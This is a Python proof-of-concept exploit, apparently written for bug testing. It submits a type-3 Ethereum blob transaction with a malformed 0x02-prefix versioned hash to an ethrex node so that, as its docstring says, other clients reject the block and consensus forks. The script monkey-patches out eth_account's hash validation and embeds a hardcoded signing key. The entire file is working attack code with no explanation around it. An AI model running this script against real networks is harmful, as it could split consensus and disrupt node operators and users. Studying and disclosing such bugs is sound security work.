#!/usr/bin/env python3
"""
item127 trigger — craft and submit a type-3 blob tx with versioned hash
prefix 0x02 directly to the ethrex RPC.

ethrex VALID_BLOB_PREFIXES = [0x01, 0x02], so it admits the tx.
All other clients (geth, erigon, besu, nethermind, reth) reject 0x02.

When ethrex includes this tx in a proposed block, other clients reject
the entire block → consensus fork.

Usage:
  python3 trigger.py <ethrex_rpc_url>
"""

import sys, json, hashlib, time, os
import requests
from eth_account import Account
import ckzg

# Monkey-patch eth_account blob validation so we can submit a tx with the
# intentionally malformed 0x02-prefix versioned hash (bypasses the check
# that compares blobVersionedHashes against the KZG commitment hash).
from eth_account.typed_transactions.blob_transactions import blob_transaction as _blob_mod
_blob_mod.BlobTransaction._validate_versioned_hashes_against_blob_data = (
    staticmethod(lambda *a, **kw: None)
)

SENDER_KEY = os.environ.get(
    'SENDER_KEY',
    '0x45a915e4d060149eb4365960e6a7a45f334393093061116b197e3240065ff2d8'
)
SENDER_ADDR = '0xa94f5374Fce5edBC8E2a8697C15331677e6EbF0B'

FIELD_ELEMENTS_PER_BLOB = 4096
BYTES_PER_FIELD_ELEMENT = 32
BLOB_SIZE = FIELD_ELEMENTS_PER_BLOB * BYTES_PER_FIELD_ELEMENT  # 131072 bytes


TRUSTED_SETUP_PATH = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), 'trusted_setup.txt'
)


def kzg_setup():
    """Load the trusted setup — pre-load once (slow)."""
    if not os.path.exists(TRUSTED_SETUP_PATH):
        raise FileNotFoundError(
            f"trusted_setup.txt not found at {TRUSTED_SETUP_PATH}.\n"
            "Fetch it with:\n"
            "  curl -sL https://raw.githubusercontent.com/ethereum/c-kzg-4844/refs/heads/main/src/trusted_setup.txt "
            f"-o {TRUSTED_SETUP_PATH}"
        )
    ts = ckzg.load_trusted_setup(TRUSTED_SETUP_PATH, 0)
    return ts


def make_blob_and_commitment(ts):
    """Create a minimal valid blob (all-zero field elements) + KZG commitment/proof."""
    blob = b'\x00' * BLOB_SIZE

    commitment = ckzg.blob_to_kzg_commitment(blob, ts)
    proof = ckzg.compute_blob_kzg_proof(blob, commitment, ts)

    # Real versioned hash: 0x01 || sha256(commitment)[1:]
    real_vh = bytes([0x01]) + hashlib.sha256(commitment).digest()[1:]
    # MALFORMED versioned hash: 0x02 || sha256(commitment)[1:]
    bad_vh  = bytes([0x02]) + hashlib.sha256(commitment).digest()[1:]

    print(f"  KZG commitment:          0x{commitment.hex()[:32]}...")
    print(f"  Real versioned hash:     0x{real_vh.hex()}")
    print(f"  Malformed (0x02) hash:   0x{bad_vh.hex()}")

    return blob, commitment, proof, bad_vh


def rpc(url, method, params=None):
    resp = requests.post(url, json={
        'jsonrpc': '2.0', 'id': 1, 'method': method,
        'params': params or []
    }, timeout=10)
    resp.raise_for_status()
    data = resp.json()
    if 'error' in data:
        raise RuntimeError(f"RPC error: {data['error']}")
    return data['result']


def get_chain_params(url):
    chain_id = int(rpc(url, 'eth_chainId'), 16)
    nonce     = int(rpc(url, 'eth_getTransactionCount', [SENDER_ADDR, 'latest']), 16)
    base_fee  = int(rpc(url, 'eth_gasPrice'), 16)
    try:
        blob_fee = int(rpc(url, 'eth_blobBaseFee'), 16)
    except Exception:
        blob_fee = 1
    return chain_id, nonce, base_fee, blob_fee


def send_blob_tx(url, ts):
    print(f"\n[trigger] Connecting to ethrex at {url}")

    chain_id, nonce, base_fee, blob_fee = get_chain_params(url)
    print(f"  chain_id={chain_id}  nonce={nonce}  base_fee={base_fee}  blob_fee={blob_fee}")

    print("\n[trigger] Generating blob + KZG proof...")
    blob, commitment, proof, bad_vh = make_blob_and_commitment(ts)

    print("\n[trigger] Constructing type-3 tx with 0x02-prefix versioned hash...")
    account = Account.from_key(SENDER_KEY)

    tx = {
        'type': '0x3',
        'chainId': chain_id,
        'nonce': nonce,
        'to': SENDER_ADDR,           # self-send, doesn't matter
        'value': 0,
        'gas': 21000,
        'maxFeePerGas': base_fee * 2,
        'maxPriorityFeePerGas': 10**9,
        'maxFeePerBlobGas': max(blob_fee * 2, 10**9),
        'blobVersionedHashes': ['0x' + bad_vh.hex()],  # 0x02 prefix — THE BUG TRIGGER
        'data': b'',
    }

    # Sign using eth_account's blob tx support
    signed = account.sign_transaction(tx, blobs=[blob])
    raw_tx = '0x' + signed.raw_transaction.hex()

    print(f"\n[trigger] Submitting to ethrex (expects acceptance — 0x02 in VALID_BLOB_PREFIXES)...")
    try:
        tx_hash = rpc(url, 'eth_sendRawTransaction', [raw_tx])
        print(f"  ✓ ethrex ACCEPTED tx: {tx_hash}")
        return tx_hash
    except RuntimeError as e:
        print(f"  ✗ ethrex REJECTED tx: {e}")
        return None


def wait_for_inclusion(url, tx_hash, timeout=120):
    print(f"\n[trigger] Waiting for tx {tx_hash} to be included (up to {timeout}s)...")
    deadline = time.time() + timeout
    while time.time() < deadline:
        receipt = rpc(url, 'eth_getTransactionReceipt', [tx_hash])
        if receipt:
            block = receipt.get('blockNumber', '?')
            status = receipt.get('status', '?')
            print(f"  ✓ Included in block {block}, status={status}")
            return receipt
        time.sleep(2)
    print("  ✗ Timed out waiting for inclusion")
    return None


def main():
    if len(sys.argv) < 2:
        print("Usage: trigger.py <ethrex_rpc_url>")
        sys.exit(1)

    url = sys.argv[1]

    print("[trigger] Loading KZG trusted setup (may take a few seconds)...")
    ts = kzg_setup()
    print("  Done.")

    tx_hash = send_blob_tx(url, ts)
    if not tx_hash:
        print("\n[trigger] FAIL — tx rejected at mempool. ethrex may have been patched.")
        sys.exit(1)

    receipt = wait_for_inclusion(url, tx_hash)
    if receipt:
        print(f"\n[trigger] SUCCESS — tx included. Run observe.sh to check for fork.")
    else:
        print(f"\n[trigger] Tx in mempool but not yet included. Re-run observe.sh shortly.")


if __name__ == '__main__':
    main()
